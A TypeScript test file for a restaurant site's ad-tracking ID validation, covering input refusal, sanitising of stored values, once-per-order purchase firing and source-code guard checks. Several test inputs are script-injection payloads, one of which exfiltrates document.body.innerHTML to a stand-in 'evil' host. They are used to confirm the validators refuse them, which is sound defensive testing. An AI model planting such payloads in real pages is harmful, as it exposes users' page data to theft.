// Restaurant ad tracking (lib/ad-tracking.ts, lib/restaurant-ad-tags.ts).
// Run: npx tsx scripts/tests/ad-tracking.test.ts
//   1. Save: IDs only. A pasted snippet, a GTM container and malformed IDs are refused.
//   2. Read: a stored value that is not an ID is dropped, never loaded.
//   3. Once per order: the per-restaurant guard.
//   4. Source guards: the marketplace never reads the IDs; Disco's events name Disco's GA4 only;
//      the purchase is sent only on the 1P link and never for Direct Entry.
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { validateAdTrackingInput, adTrackingFromRow, sanitizeAdTracking, PG_PATTERNS, GOOGLE_ADS_ID_RE, GA4_ID_RE, CONVERSION_LABEL_RE, META_PIXEL_ID_RE } from '../../lib/ad-tracking'
import { firstRestaurantPurchase } from '../../lib/restaurant-ad-tags'

const read = (p: string) => readFileSync(new URL(`../../${p}`, import.meta.url), 'utf8')
let n = 0
const ok = (label: string, fn: () => void) => { fn(); n++; console.log(`  PASS  ${label}`) }
const refused = (input: Parameters<typeof validateAdTrackingInput>[0], field: string) => {
  const r = validateAdTrackingInput(input)
  assert.equal(r.ok, false, `expected refusal for ${JSON.stringify(input)}`)
  if (!r.ok) assert.ok((r.errors as Record<string, string>)[field], `expected an error on ${field}`)
}

console.log('\nad tracking: save')
ok('valid AW + G + label + pixel are accepted, prefixes upper-cased', () => {
  const r = validateAdTrackingInput({ googleTagIds: ' aw-123456789 , g-abc123def4 ', googleConversionLabel: 'AbC-D_efG-h12345', metaPixelId: '123456789012345' })
  assert.ok(r.ok)
  if (r.ok) assert.deepEqual(r.value, { googleAdsId: 'AW-123456789', ga4Id: 'G-ABC123DEF4', googleConversionLabel: 'AbC-D_efG-h12345', metaPixelId: '123456789012345' })
})
ok('all blank clears everything', () => {
  const r = validateAdTrackingInput({ googleTagIds: '', googleConversionLabel: '', metaPixelId: '' })
  assert.ok(r.ok); if (r.ok) assert.deepEqual(r.value, { googleAdsId: null, ga4Id: null, googleConversionLabel: null, metaPixelId: null })
})
const SNIPPET_G = `<!-- Google tag (gtag.js) --><script async src="https://www.googletagmanager.com/gtag/js?id=AW-123456789"></script><script>gtag('config','AW-123456789');</script>`
const SNIPPET_M = `<script>!function(f,b,e,v,n,t,s){}(window,document,'script','https://connect.facebook.net/en_US/fbevents.js');fbq('init', '123456789012345');</script>`
ok('pasted Google snippet refused', () => refused({ googleTagIds: SNIPPET_G }, 'googleTagIds'))
ok('pasted Meta snippet refused', () => refused({ metaPixelId: SNIPPET_M }, 'metaPixelId'))
ok('script-breaking ID refused', () => refused({ googleTagIds: "AW-1');fetch('//evil?'+document.body.innerHTML)//" }, 'googleTagIds'))
ok('GTM container refused', () => refused({ googleTagIds: 'GTM-ABC1234' }, 'googleTagIds'))
ok('GTM alongside a valid ID refused', () => refused({ googleTagIds: 'AW-123456789, GTM-ABC1234' }, 'googleTagIds'))
ok('malformed IDs refused', () => {
  for (const g of ['AW-12', 'AW-123456789012', 'G-abc', 'UA-12345-1', 'G-ABC123DEF4X5Y6', '123456789']) refused({ googleTagIds: g }, 'googleTagIds')
  for (const m of ['12345', '12345678901234567', '1234567890abcde', '123 456 789 012 345']) refused({ metaPixelId: m }, 'metaPixelId')
  for (const l of ['short', 'has space in it', 'a'.repeat(41), 'AW-123456789/AbC-D_efG-h12345']) refused({ googleTagIds: 'AW-123456789', googleConversionLabel: l }, 'googleConversionLabel')
})
ok('two Google Ads IDs refused', () => refused({ googleTagIds: 'AW-123456789 AW-987654321' }, 'googleTagIds'))
ok('label without a Google Ads ID refused', () => refused({ googleTagIds: 'G-ABC123DEF4', googleConversionLabel: 'AbC-D_efG-h12345' }, 'googleConversionLabel'))
ok('non-string values refused', () => { refused({ googleTagIds: ['AW-123456789'] }, 'googleTagIds'); refused({ metaPixelId: 123456789012345 }, 'metaPixelId') })

console.log('\nad tracking: read')
ok('a hostile stored value is dropped, the valid ones kept', () => {
  const c = adTrackingFromRow({ ad_google_ads_id: "AW-1');alert(1)//", ad_ga4_id: 'G-ABC123DEF4', ad_google_conversion_label: 'AbC-D_efG-h12345', ad_meta_pixel_id: '<script>x</script>' })
  assert.deepEqual(c, { googleAdsId: null, ga4Id: 'G-ABC123DEF4', googleConversionLabel: null, metaPixelId: null })
})
ok('GTM stored by hand is dropped', () => assert.equal(adTrackingFromRow({ ad_ga4_id: 'GTM-ABC1234' }).ga4Id, null))
ok('the browser-side check drops the same values', () => {
  assert.deepEqual(sanitizeAdTracking({ googleAdsId: 'AW-123456789', metaPixelId: "1');x('" }), { googleAdsId: 'AW-123456789', ga4Id: null, googleConversionLabel: null, metaPixelId: null })
})
ok('the Postgres CHECK patterns match the JS rules', () => {
  assert.equal(PG_PATTERNS.googleAds, GOOGLE_ADS_ID_RE.source)
  assert.equal(PG_PATTERNS.ga4, GA4_ID_RE.source)
  assert.equal(PG_PATTERNS.label, CONVERSION_LABEL_RE.source)
  assert.equal(PG_PATTERNS.metaPixel, META_PIXEL_ID_RE.source)
})

console.log('\nad tracking: once per order')
ok('first time true, then false, per restaurant', () => {
  const m = new Map<string, string>()
  const store = { getItem: (k: string) => m.get(k) ?? null, setItem: (k: string, v: string) => void m.set(k, v) }
  assert.equal(firstRestaurantPurchase('r1', '900001', store), true)
  assert.equal(firstRestaurantPurchase('r1', '900001', store), false)
  assert.equal(firstRestaurantPurchase('r2', '900001', store), true, 'order numbers repeat across restaurants')
})
ok('blocked storage still sends (never drops a real purchase)', () => {
  const store = { getItem: () => { throw new Error('blocked') }, setItem: () => { throw new Error('blocked') } }
  assert.equal(firstRestaurantPurchase('r1', '1', store), true)
  assert.equal(firstRestaurantPurchase('r1', '1', null), true)
})

console.log('\nad tracking: source guards')
const shared = read('app/(customer)/restaurants/[slug]/shared.tsx')
ok('the ordering page reads the IDs only on the 1P route', () => {
  const reads = shared.match(/readAdTrackingSafe\([^)]*\)/g) || []
  assert.equal(reads.length, 2)
  assert.equal((shared.match(/isFirstParty \? await readAdTrackingSafe\(/g) || []).length, 2)
})
ok('CONTROL: an unguarded read would be caught', () => {
  const doctored = shared.replace('isFirstParty ? await readAdTrackingSafe(native.reference) : null', 'await readAdTrackingSafe(native.reference)')
  assert.notEqual((doctored.match(/isFirstParty \? await readAdTrackingSafe\(/g) || []).length, 2)
})
ok("Disco's events name Disco's GA4 only", () => {
  assert.match(read('lib/analytics.ts'), /send_to: DISCO_GA4_ID/)
  for (const p of ['app/(customer)/fullmap/page.tsx', 'app/(customer)/dinova-demo/DinovaDemo.tsx']) {
    assert.ok(!read(p).includes("gtag('event', name, params)"), `${p} sends to every configured ID`)
  }
})
ok('the purchase is sent only on the 1P link and never for Direct Entry', () => {
  assert.match(read('app/(customer)/restaurants/[slug]/CheckoutDrawer.tsx'), /if \(isFirstParty && !isDirectEntry\) \{\s*try \{ fireRestaurantPurchase\(/)
})
ok('the confirmation page never sends a purchase', () => {
  assert.ok(!read('app/(customer)/order-confirmation/[orderRef]/ConfirmationClient.tsx').includes('fireRestaurantPurchase'))
  assert.match(read('app/api/order/ad-tags/route.ts'), /source_of_order !== 'FAMILYMEAL' \|\| o\.is_direct_entry/)
})
ok('the loader checks the team cookie and the advertising opt-out', () => {
  const src = read('lib/restaurant-ad-tags.ts')
  assert.ok(src.includes("document.cookie.includes('disco_internal=true')"))
  assert.match(src, /metaAllowed = !!config\.metaPixelId && !adTrackingOptedOut\(\)/)
  assert.match(src, /fbq\('set', 'autoConfig', false, id\)/)
})

console.log(`\n${n} passed`)
